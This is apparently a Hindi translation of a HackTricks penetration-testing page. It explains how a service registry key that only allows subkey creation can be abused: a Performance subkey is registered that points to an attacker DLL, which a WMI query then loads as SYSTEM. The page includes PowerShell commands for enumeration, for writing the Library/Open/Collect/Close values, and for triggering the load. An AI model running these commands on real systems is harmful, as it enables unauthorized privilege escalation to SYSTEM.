# <span class="translation-source-anchor" id="appenddataaddsubdirectory-permission-over-service-registry"></span>Service Registry पर AppendData/AddSubdirectory अनुमति

{{#include ../../banners/hacktricks-training.md}}

**मूल पोस्ट यहाँ है** [**https://itm4n.github.io/windows-registry-rpceptmapper-eop/**](https://itm4n.github.io/windows-registry-rpceptmapper-eop/)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="summary"></span>सारांश

यदि सेवा की रजिस्ट्री कुंजी पर आपके पास केवल **`Create Subkey`** / **`AppendData/AddSubdirectory`** अनुमति है, तो भी यह विशेषाधिकार-वृद्धि का एक अच्छा सुराग है। आमतौर पर आप `ImagePath`, `ServiceDll` या अन्य मौजूदा मानों को सीधे अधिलेखित **नहीं कर सकते** , लेकिन फिर भी आप इसके अंतर्गत एक **`Performance`** चाइल्ड कुंजी बना सकते हैं:

- **`HKLM\SYSTEM\CurrentControlSet\Services\RpcEptMapper`**
- **`HKLM\SYSTEM\CurrentControlSet\Services\Dnscache`**
- कोई भी अन्य **`HKLM\SYSTEM\CurrentControlSet\Services\<service>`** कुंजी जहाँ आपके टोकन के पास **`KEY_CREATE_SUB_KEY`** अनुमति हो

तरकीब यह है कि Windows अब भी पुराने **PerfLib V1** पंजीकरण मॉडल का समर्थन करता है। यदि किसी सेवा में **`Performance`** सबकी है, तो प्रदर्शन काउंटर का उपभोक्ता डेटा माँगने पर Windows वहाँ से DLL लोड कर सकता है।

Microsoft के दस्तावेज़ों के अनुसार, न्यूनतम पंजीकरण यह है:<sup>[[1]](#references)</sup>

```text
HKLM\SYSTEM\CurrentControlSet\Services\<service>\Performance
  Library = C:\Path\payload.dll
  Open    = OpenPerfData
  Collect = CollectPerfData
  Close   = ClosePerfData
```

इसलिए हमले के नज़रिए से अहम बात यह है: **सेवा की रजिस्ट्री में मिली जानकारी को सिर्फ़ इसलिए नज़रअंदाज़ `CreateSubKey` न करें कि आपको `SetValue` के बजाय केवल अनुमति मिली है**।<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="why-this-is-enough-for-code-execution"></span>कोड निष्पादन के लिए यह क्यों पर्याप्त है

आमतौर पर इन सेवाओं में `Performance` सबकी डिफ़ॉल्ट रूप से **मौजूद नहीं** होती, इसलिए आपको **`KEY_CREATE_SUB_KEY`** अनुमति चाहिए। कुंजी मौजूद होने और उसमें `Library`/`Open`/`Collect`/`Close` होने पर, कोई भी **प्रदर्शन काउंटर उपभोक्ता** DLL लोड होने की प्रक्रिया शुरू कर सकता है।<sup>[[3]](#references)</sup>

कुछ अहम विवरण:

- **`Library`** मान किसी **DLL के पूर्ण पथ** की ओर संकेत कर सकता है।
- DLL को **`OpenPerfData`**, **`CollectPerfData`** और **`ClosePerfData`** निर्यात करने चाहिए और `ERROR_SUCCESS` लौटाना चाहिए।
- कोड **उपभोक्ता के संदर्भ में** चलता है, **ज़रूरी नहीं कि स्वयं असुरक्षित सेवा प्रक्रिया में**।
- पारंपरिक `RpcEptMapper` / `Dnscache` मामले में, **WMI प्रदर्शन क्वेरी** के कारण **`wmiprvse.exe`** DLL को **`NT AUTHORITY\SYSTEM`** के रूप में लोड कर सकता है।

इसीलिए जाँच के दौरान इस अनुमति को आसानी से नज़रअंदाज़ किया जा सकता है: मूल सेवा कुंजी पर "पूरी तरह लिखने योग्य" अनुमति नहीं है, फिर भी इसका दुरुपयोग किया जा सकता है।

## <span class="translation-source-anchor" id="quick-enumeration"></span>त्वरित गणना

**AccessChk** से मैन्युअल जाँच:

```bash
accesschk.exe -k -w hklm\system\currentcontrolset\services\rpceptmapper
accesschk.exe -k -w hklm\system\currentcontrolset\services\dnscache
```

सेवा कुंजियों पर **`CreateSubKey`** अनुमति वाले कम विशेषाधिकार प्राप्त प्रिंसिपल खोजने के लिए PowerShell उदाहरण:

```powershell
Get-ChildItem HKLM:\SYSTEM\CurrentControlSet\Services | ForEach-Object {
  $weak = (Get-Acl $_.PSPath).Access | Where-Object {
    $_.AccessControlType -eq 'Allow' -and
    ($_.RegistryRights -band [System.Security.AccessControl.RegistryRights]::CreateSubKey) -eq [System.Security.AccessControl.RegistryRights]::CreateSubKey -and
    $_.IdentityReference -match 'Users|Authenticated Users|INTERACTIVE|Network Configuration Operators'
  }
  if ($weak) {
    [pscustomobject]@{Service=$_.PSChildName; Principals=($weak.IdentityReference -join ', '); Rights=($weak.RegistryRights -join '; ')}
  }
}
```

उपयोगी टूल:

- **PrivescCheck**: इस प्रकार की समस्या खोजने के लिए विशेष रूप से `Get-ModifiableRegistryPath` बनाया गया था।<sup>[[3]](#references)</sup>
- **SharpUp**: `SharpUp.exe audit ModifiableServiceRegistryKeys`
- **परफ्यूज़न**: पुराने संवेदनशील लक्ष्यों पर DLL ड्रॉप, `Performance` पंजीकरण, WMI ट्रिगर, टोकन डुप्लिकेशन और सफ़ाई को स्वचालित करता है (उदाहरण के लिए: `Perfusion.exe -c cmd -i -k Dnscache`)।<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="abuse-flow"></span>दुरुपयोग की प्रक्रिया

`Performance` सबकी बनाएँ और आवश्यक मान भरें:<sup>[[3]](#references)</sup>

```powershell
$svc = 'RpcEptMapper' # or Dnscache / NetBT / another vulnerable service
$k = "HKLM:\SYSTEM\CurrentControlSet\Services\$svc\Performance"
New-Item $k -Force | Out-Null
New-ItemProperty $k -Name Library -Value "$pwd\payload.dll" -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Open -Value 'OpenPerfData' -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Collect -Value 'CollectPerfData' -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Close -Value 'ClosePerfData' -PropertyType String -Force | Out-Null
```

इसके बाद **विशेषाधिकार-युक्त** परफ़ॉर्मेंस कंज़्यूमर ट्रिगर करें। इसका एक पारंपरिक उदाहरण `Win32_Perf*` क्लास पर WMI क्वेरी है:<sup>[[3]](#references)</sup>

```powershell
powershell.exe -NoProfile -Command "Get-WmiObject -List | Where-Object { $_.Name -like 'Win32_Perf*' } | Out-Null"
```

संचालन संबंधी टिप्पणियाँ:

- **`perfmon.exe`** चलाना यह जाँचने के लिए उपयोगी है कि काउंटर पंजीकरण सही है, लेकिन आमतौर पर इससे DLL केवल **आपके अपने उपयोगकर्ता संदर्भ** में लोड होती है।
- वास्तविक LPE के लिए, **WMI** जैसे **विशेषाधिकार-युक्त** कंज़्यूमर को ट्रिगर करें।
- यदि आप अपना एक्सप्लॉइट लिख रहे हैं, तो DLL के भीतर से सीधे `cmd.exe` शुरू करने पर आमतौर पर आपको **सेशन 0** में शेल मिलता है। `Perfusion` हमलावर के सेशन में निलंबित अवस्था में बनाई गई प्रक्रिया में विशेषाधिकार-युक्त टोकन की डुप्लिकेट बनाकर इस समस्या का समाधान करता है।<sup>[[4]](#references)</sup>
- DLL का आर्किटेक्चर लक्ष्य कंज़्यूमर के आर्किटेक्चर से मेल खाना चाहिए (**x64 सिस्टम पर x64**)।

## <span class="translation-source-anchor" id="version-notes--recent-developments"></span>संस्करण संबंधी टिप्पणियाँ / हाल के घटनाक्रम

ऐतिहासिक रूप से, पहले से मौजूद कमज़ोर कुंजियाँ थीं:<sup>[[4]](#references)</sup>

- **Windows 7 / Windows Server 2008 R2**: `RpcEptMapper` और `Dnscache`
- **विंडोज़ 8 / विंडोज़ सर्वर 2012**: `RpcEptMapper`

`Perfusion` के अनुसार, **अप्रैल 2021** के अपडेट ने अपडेट किए गए **Windows 8 / Windows Server 2012** पर आसान एक्सप्लॉइटेशन का रास्ता बंद कर दिया, जबकि **Windows 7 / Windows Server 2008 R2** पर **`Dnscache`** के ज़रिए अब भी एक्सप्लॉइट किया जा सकता था।<sup>[[4]](#references)</sup>

यह प्रिमिटिव **सिर्फ़ ऐतिहासिक नहीं है**। **जनवरी 2025** में, Microsoft ने AD DS से जुड़ी एक समस्या को पैच किया, जिसमें **`Network Configuration Operators`** समूह के सदस्य **`Dnscache`** और **`NetBT`** के अंतर्गत सबकी बना सकते थे, और समर्थित सिस्टम पर **Performance-counter DLL पंजीकरण** के इसी विचार का फिर से इस्तेमाल करके **SYSTEM** तक पहुँचा जा सकता था।<sup>[[2]](#references)</sup>

इसलिए आज की सामान्य सीख यह है: जब भी किसी कम विशेषाधिकार वाले प्रिंसिपल के पास **`CreateSubKey`** की अनुमति हो **`HKLM\SYSTEM\CurrentControlSet\Services\<service>`**, तो निष्कर्ष को ख़ारिज करने से पहले जाँचें कि क्या **`Performance`** चाइल्ड कुंजी पर्याप्त है।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Microsoft Learn - ऐप्लिकेशन की Performance कुंजी बनाना](https://learn.microsoft.com/en-us/windows/win32/perfctrs/creating-the-applications-performance-key)
- [2] [BirkeP - Active Directory Domain Services में विशेषाधिकार-वृद्धि की कमज़ोरी (CVE-2025-21293)](https://birkep.github.io/posts/Windows-LPE/)
- [3] [itm4n - Windows RpcEptMapper सेवा की असुरक्षित रजिस्ट्री अनुमतियों से विशेषाधिकार-वृद्धि](https://itm4n.github.io/windows-registry-rpceptmapper-eop/)
- [4] [itm4n - Perfusion (RpcEptMapper रजिस्ट्री कुंजी अनुमतियों की कमज़ोरी के लिए एक्सप्लॉइट)](https://github.com/itm4n/Perfusion)

{{#include ../../banners/hacktricks-training.md}}
